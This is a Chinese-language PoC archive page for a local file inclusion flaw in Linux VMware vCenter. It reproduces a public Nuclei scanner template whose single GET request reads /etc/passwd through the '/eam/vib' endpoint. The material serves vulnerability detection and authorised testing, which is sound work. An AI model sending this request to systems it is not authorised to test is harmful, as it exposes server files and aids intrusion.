---
title: 'vmware-vcenter-lfi-linux: Linux Vmware Vcenter - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: vmware
product: VMware vCenter
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-vcenter-lfi-linux.yaml
biupoc_url: https://poc.biu.life/ti/9wk2CpteDNBaCf2sZqA25hI3VTKA3OTIE4av5E0diyych3TBsiOk4cflV_Dz_QmyUviQ811pe7l0-BC5RU6fpVal4ZWqNGYaoHVlsrpkVqNs0BU
references:
- https://s4e.io/tools/linux-vmware-vcenter-local-file-inclusion
- https://beaglesecurity.com/blog/vulnerability/vmware-vcenter-lfi-for-linux-appliances.html
- https://www.acunetix.com/vulnerabilities/web/unauthenticated-arbitrary-file-read-vulnerability-in-vmware-vcenter/
- https://kuldeep.io/posts/path-traversal-paradise/
- https://s4e.io/tools/vmware-vcenter-local-file-inclusion-scanner
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://cloud.tencent.com/developer/article/2204664
- https://github.com/Elsfa7-110/kenzer-templates
- https://developer.volcengine.com/articles/7399870983362445366
---

# vmware-vcenter-lfi-linux: Linux Vmware Vcenter - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9wk2CpteDNBaCf2sZqA25hI3VTKA3OTIE4av5E0diyych3TBsiOk4cflV_Dz_QmyUviQ811pe7l0-BC5RU6fpVal4ZWqNGYaoHVlsrpkVqNs0BU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：VMware vCenter
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Linux appliance based Vmware Vcenter is vulnerable to local file inclusion.

## PoC

```yaml
id: vmware-vcenter-lfi-linux

info:
  name: Linux Vmware Vcenter - Local File Inclusion
  author: PR3R00T
  severity: high
  description: Linux appliance based Vmware Vcenter is vulnerable to local file inclusion.
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22,CWE-73
  metadata:
    max-request: 1
  tags: vmware,lfi,vcenter,linux,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/eam/vib?id=/etc/passwd"

    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
# digest: 4b0a00483046022100851d2da597372ad1e46d3e0904373c41fb81e075e882e80319277ff0886bac0d02210099398cb7e7ee1156412a5506828607d4f61d1b961f349ecabe30d2ce4435836f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_vmware-vcenter-lfi-linux-linux-vmware-vcenter-local-file-inclusion.yaml`](../../pocs/2025/2025_vmware-vcenter-lfi-linux-linux-vmware-vcenter-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/vmware/vmware-vcenter-lfi-linux.yaml
- https://s4e.io/tools/linux-vmware-vcenter-local-file-inclusion
- https://beaglesecurity.com/blog/vulnerability/vmware-vcenter-lfi-for-linux-appliances.html
- https://www.acunetix.com/vulnerabilities/web/unauthenticated-arbitrary-file-read-vulnerability-in-vmware-vcenter/
- https://kuldeep.io/posts/path-traversal-paradise/
- https://s4e.io/tools/vmware-vcenter-local-file-inclusion-scanner
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
- https://cloud.tencent.com/developer/article/2204664
- https://github.com/Elsfa7-110/kenzer-templates
- https://developer.volcengine.com/articles/7399870983362445366
